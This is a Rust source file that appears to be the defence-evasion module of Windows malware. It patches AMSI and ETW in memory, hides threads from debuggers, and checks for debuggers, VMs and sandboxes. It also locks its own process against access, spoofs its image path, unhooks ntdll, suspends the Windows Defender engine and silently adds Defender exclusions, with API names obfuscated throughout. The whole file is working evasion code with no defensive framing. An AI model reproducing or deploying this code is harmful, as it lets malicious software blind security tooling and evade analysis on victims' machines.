// language: Rust, file: src/core/defense.rs
// v0.3.1 — local PE structs, ToolHelp imports, CloseHandle.ok()
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress, LoadLibraryA};
use windows::Win32::System::Memory::{VirtualProtect, PAGE_PROTECTION_FLAGS, PAGE_EXECUTE_READWRITE};
use windows::Win32::System::Threading::{GetCurrentProcess, GetCurrentThread, OpenProcess, PROCESS_SUSPEND_RESUME};
use windows::Win32::System::Diagnostics::Debug::{GetThreadContext, CONTEXT, CONTEXT_FLAGS};
use windows::Win32::System::Diagnostics::ToolHelp::{
    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW,
    PROCESSENTRY32W, TH32CS_SNAPPROCESS,
};
use windows::Win32::System::SystemInformation::{GetSystemInfo, SYSTEM_INFO};
use windows::Win32::System::Registry::{RegOpenKeyExA, RegQueryValueExA, RegCloseKey, HKEY_LOCAL_MACHINE, KEY_READ};
use windows::Win32::Security::{ACL, PROTECTED_DACL_SECURITY_INFORMATION};
use windows::Win32::Security::Authorization::{
    BuildExplicitAccessWithNameW, SetEntriesInAclW, SetSecurityInfo,
    SE_KERNEL_OBJECT, EXPLICIT_ACCESS_W, DENY_ACCESS,
};
use windows::Win32::Foundation::CloseHandle;
use windows::core::{w, PCSTR};
use obfstr::obfstr;
use std::ffi::CString;
use std::process::Command;

const ACCESS_DENY_MASK: u32 = 0x0001 | 0x0800 | 0x0020 | 0x0002;
const CONTEXT_DEBUG_REGS: u32 = 0x00010000 | 0x00000010;
const NO_INHERITANCE: u32 = 0;

// === local PE structs — avoids windows crate import path issues ===
#[repr(C)]
struct DosHeader {
    _pad: [u8; 60],
    e_lfanew: i32,
}

#[repr(C)]
struct FileHeader {
    machine: u16,
    number_of_sections: u16,
    time_date_stamp: u32,
    pointer_to_symbol_table: u32,
    number_of_symbols: u32,
    size_of_optional_header: u16,
    characteristics: u16,
}

#[repr(C)]
struct NtHeaders64 {
    signature: u32,
    file_header: FileHeader,
}

#[repr(C)]
struct SectionHeader {
    name: [u8; 8],
    virtual_size: u32,
    virtual_address: u32,
    size_of_raw_data: u32,
    pointer_to_raw_data: u32,
    pointer_to_relocations: u32,
    pointer_to_linenumbers: u32,
    number_of_relocations: u16,
    number_of_linenumbers: u16,
    characteristics: u32,
}

pub unsafe fn patch_amsi_etw() {
    if let Ok(ntdll) = GetModuleHandleA(PCSTR(obfstr!("ntdll.dll").as_ptr() as *const u8)) {
        if let Some(addr) = GetProcAddress(ntdll, PCSTR(obfstr!("EtwEventWrite").as_ptr() as *const u8)) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 3, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 3] = [0x33, 0xC0, 0xC3];
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 3);
            let _ = VirtualProtect(addr as *const _, 3, old, &mut old);
        }
    }
    if let Ok(amsi) = LoadLibraryA(PCSTR(obfstr!("amsi.dll").as_ptr() as *const u8)) {
        if let Some(addr) = GetProcAddress(amsi, PCSTR(obfstr!("AmsiScanBuffer").as_ptr() as *const u8)) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 8, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 8] = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x18, 0x00];
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 8);
            let _ = VirtualProtect(addr as *const _, 8, old, &mut old);
        }
    }
}

pub unsafe fn hide_threads() {
    if let Ok(ntdll) = GetModuleHandleA(PCSTR(obfstr!("ntdll.dll").as_ptr() as *const u8)) {
        if let Some(nt_set) = GetProcAddress(ntdll, PCSTR(obfstr!("NtSetInformationThread").as_ptr() as *const u8)) {
            let func: unsafe extern "system" fn(windows::Win32::Foundation::HANDLE, u32, *const core::ffi::c_void, u32) -> i32 = std::mem::transmute(nt_set);
            let _ = func(GetCurrentThread(), 0x11, std::ptr::null(), 0);
        }
    }
}

pub fn safe_to_run() -> bool {
    if cfg!(target_arch = "x86_64") && peb_being_debugged() { return false; }
    if hw_breakpoints_present() { return false; }
    if vm_signature() { return false; }
    if sandbox_footprint() { return false; }
    true
}

#[cfg(target_arch = "x86_64")]
fn peb_being_debugged() -> bool {
    unsafe {
        let peb: usize;
        core::arch::asm!("mov {p}, gs:[0x60]", p = out(reg) peb);
        let being_debugged = *((peb + 0x02) as *const u8);
        let nt_global_flag = *((peb + 0xBC) as *const u32);
        being_debugged != 0 || (nt_global_flag & 0x70) != 0
    }
}

#[cfg(not(target_arch = "x86_64"))]
fn peb_being_debugged() -> bool { false }

fn hw_breakpoints_present() -> bool {
    unsafe {
        let mut ctx = CONTEXT::default();
        ctx.ContextFlags = CONTEXT_FLAGS(CONTEXT_DEBUG_REGS);
        if GetThreadContext(GetCurrentThread(), &mut ctx).is_err() { return false; }
        ctx.Dr0 != 0 || ctx.Dr1 != 0 || ctx.Dr2 != 0 || ctx.Dr3 != 0
    }
}

fn vm_signature() -> bool {
    unsafe {
        let sub = CString::new("HARDWARE\\DESCRIPTION\\System\\BIOS").unwrap();
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExA(HKEY_LOCAL_MACHINE, PCSTR(sub.as_ptr() as *const u8), 0, KEY_READ, &mut hkey).is_err() {
            return false;
        }
        for val in ["SystemManufacturer", "SystemProductName", "BIOSVendor"] {
            let name = CString::new(val).unwrap();
            let mut buf = [0u8; 64];
            let mut len = buf.len() as u32;
            let _ = RegQueryValueExA(hkey, PCSTR(name.as_ptr() as *const u8), None, None, Some(buf.as_mut_ptr()), Some(&mut len));
            let s = String::from_utf8_lossy(&buf[..len as usize]).to_lowercase();
            for sig in ["vmware", "qemu", "xen", "virtualbox", "hyper-v"] {
                if s.contains(sig) {
                    let _ = RegCloseKey(hkey);
                    return true;
                }
            }
        }
        let _ = RegCloseKey(hkey);
    }
    for dll in ["sbiedll.dll", "dbghelp.dll", "api_log.dll", "vboxhook.dll"] {
        let c = CString::new(dll).unwrap();
        unsafe {
            if let Ok(h) = GetModuleHandleA(PCSTR(c.as_ptr() as *const u8)) {
                if h.0 as usize != 0 { return true; }
            }
        }
    }
    false
}

fn sandbox_footprint() -> bool {
    unsafe {
        let mut si = SYSTEM_INFO::default();
        GetSystemInfo(&mut si);
        if si.dwNumberOfProcessors < 4 { return true; }
    }
    false
}

pub fn protect_process() -> Result<(), ()> {
    unsafe {
        let mut ea: EXPLICIT_ACCESS_W = std::mem::zeroed();
        BuildExplicitAccessWithNameW(&mut ea, w!("EVERYONE"), ACCESS_DENY_MASK, DENY_ACCESS, NO_INHERITANCE);
        let mut new_dacl: *mut ACL = std::ptr::null_mut();
        if SetEntriesInAclW(Some(&[ea]), None, &mut new_dacl).is_err() { return Err(()); }
        let r = SetSecurityInfo(
            GetCurrentProcess(), SE_KERNEL_OBJECT, PROTECTED_DACL_SECURITY_INFORMATION,
            None, None, Some(new_dacl as *const ACL), None,
        );
        if r.is_err() { return Err(()); }
    }
    Ok(())
}

#[cfg(target_arch = "x86_64")]
pub fn rename_peb(basename: &str) {
    let path = format!("C:\\Windows\\System32\\{}", basename);
    let w_vec: Vec<u16> = path.encode_utf16().chain(std::iter::once(0)).collect();
    let bytes_wo_null = (w_vec.len() - 1) * 2;
    unsafe {
        let peb: usize;
        core::arch::asm!("mov {p}, gs:[0x60]", p = out(reg) peb);
        let params = *((peb + 0x20) as *const usize);
        let img_max = *((params + 0x62) as *const u16) as usize;
        let img_buf = *((params + 0x68) as *const *mut u16);
        if bytes_wo_null + 2 <= img_max {
            std::ptr::copy_nonoverlapping(w_vec.as_ptr(), img_buf, w_vec.len());
            *((params + 0x60) as *mut u16) = bytes_wo_null as u16;
        }
        let cmd_max = *((params + 0x72) as *const u16) as usize;
        let cmd_buf = *((params + 0x78) as *const *mut u16);
        if bytes_wo_null + 2 <= cmd_max {
            std::ptr::copy_nonoverlapping(w_vec.as_ptr(), cmd_buf, w_vec.len());
            *((params + 0x70) as *mut u16) = bytes_wo_null as u16;
        }
    }
}

#[cfg(not(target_arch = "x86_64"))]
pub fn rename_peb(_: &str) {}

// === Defender bypass 1: unhook ntdll ===
pub unsafe fn unhook_ntdll() {
    let ntdll_str = b"ntdll.dll\0";
    let hooked = match GetModuleHandleA(PCSTR(ntdll_str.as_ptr() as *const u8)) {
        Ok(h) => h.0 as usize,
        Err(_) => return,
    };

    let buf = match std::fs::read("C:\\Windows\\System32\\ntdll.dll") {
        Ok(b) => b,
        Err(_) => return,
    };

    let dos = buf.as_ptr() as *const DosHeader;
    let e_lfanew = (*dos).e_lfanew as usize;
    let nt = (buf.as_ptr() as usize + e_lfanew) as *const NtHeaders64;
    let size_of_opt_header = (*nt).file_header.size_of_optional_header as usize;
    let num_sections = (*nt).file_header.number_of_sections as usize;
    // section headers come after signature(4) + file_header(20) + optional_header
    let sections = ((nt as usize) + 4 + std::mem::size_of::<FileHeader>() + size_of_opt_header) as *const SectionHeader;

    let mem_dos = hooked as *const DosHeader;
    let mem_e_lfanew = (*mem_dos).e_lfanew as usize;
    let mem_nt = (hooked + mem_e_lfanew) as *const NtHeaders64;
    let mem_size_of_opt = (*mem_nt).file_header.size_of_optional_header as usize;
    let mem_sections = ((mem_nt as usize) + 4 + std::mem::size_of::<FileHeader>() + mem_size_of_opt) as *const SectionHeader;

    for i in 0..num_sections {
        let section = &*sections.add(i);
        let name: &[u8] = &section.name;
        if name.len() >= 5 && &name[0..5] == b".text" {
            let file_offset = section.pointer_to_raw_data as usize;
            let text_size = section.virtual_size as usize;
            let mem_text_va = hooked + section.virtual_address as usize;
            let file_text_ptr = buf.as_ptr().wrapping_add(file_offset);

            let mut old = PAGE_PROTECTION_FLAGS(0);
            if VirtualProtect(mem_text_va as *const _, text_size, PAGE_EXECUTE_READWRITE, &mut old).is_err() {
                return;
            }
            std::ptr::copy_nonoverlapping(file_text_ptr, mem_text_va as *mut u8, text_size);
            let _ = VirtualProtect(mem_text_va as *const _, text_size, old, &mut old);
            return;
        }
    }
}

// === Defender bypass 2: suspend MsMpEng.exe ===
pub fn suspend_defender_engine() {
    unsafe {
        let snap = match CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) {
            Ok(s) => s,
            Err(_) => return,
        };
        let mut pe = PROCESSENTRY32W {
            dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32,
            ..Default::default()
        };
        if Process32FirstW(snap, &mut pe).is_err() {
            let _ = CloseHandle(snap).ok();
            return;
        }
        let mut target_pid = 0u32;
        loop {
            let name_bytes: &[u16] = &pe.szExeFile;
            let name: String = name_bytes.iter()
                .take_while(|&&c| c != 0)
                .map(|&c| char::from_u32(c as u32).unwrap_or(' '))
                .collect();
            if name.eq_ignore_ascii_case("MsMpEng.exe") {
                target_pid = pe.th32ProcessID;
                break;
            }
            if Process32NextW(snap, &mut pe).is_err() { break; }
        }
        let _ = CloseHandle(snap).ok();
        if target_pid == 0 { return; }

        let hproc = match OpenProcess(PROCESS_SUSPEND_RESUME, false, target_pid) {
            Ok(h) => h,
            Err(_) => return,
        };

        let ntdll_str = b"ntdll.dll\0";
        if let Ok(ntdll) = GetModuleHandleA(PCSTR(ntdll_str.as_ptr() as *const u8)) {
            let susp_str = b"NtSuspendProcess\0";
            if let Some(addr) = GetProcAddress(ntdll, PCSTR(susp_str.as_ptr() as *const u8)) {
                let func: unsafe extern "system" fn(windows::Win32::Foundation::HANDLE) -> i32 =
                    std::mem::transmute(addr);
                let _ = func(hproc);
            }
        }
        let _ = CloseHandle(hproc).ok();
    }
}

// === Defender bypass 3: Add-MpPreference exclusion ===
pub fn add_defender_exclusion(path: &str) {
    let admin_check = Command::new("cmd.exe")
        .args(["/C", "net session >nul 2>&1 && echo ADMIN || echo NO"])
        .output();
    let is_admin = match admin_check {
        Ok(o) => String::from_utf8_lossy(&o.stdout).contains("ADMIN"),
        Err(_) => false,
    };
    if !is_admin { return; }

    let safe_path = path.replace('"', "");
    let ps = format!(
        "Add-MpPreference -ExclusionPath \"{}\" -ErrorAction SilentlyContinue; \
         Add-MpPreference -ExclusionProcess \"{}\" -ErrorAction SilentlyContinue",
        safe_path, safe_path
    );
    let _ = Command::new("powershell")
        .args(["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps])
        .spawn();
}
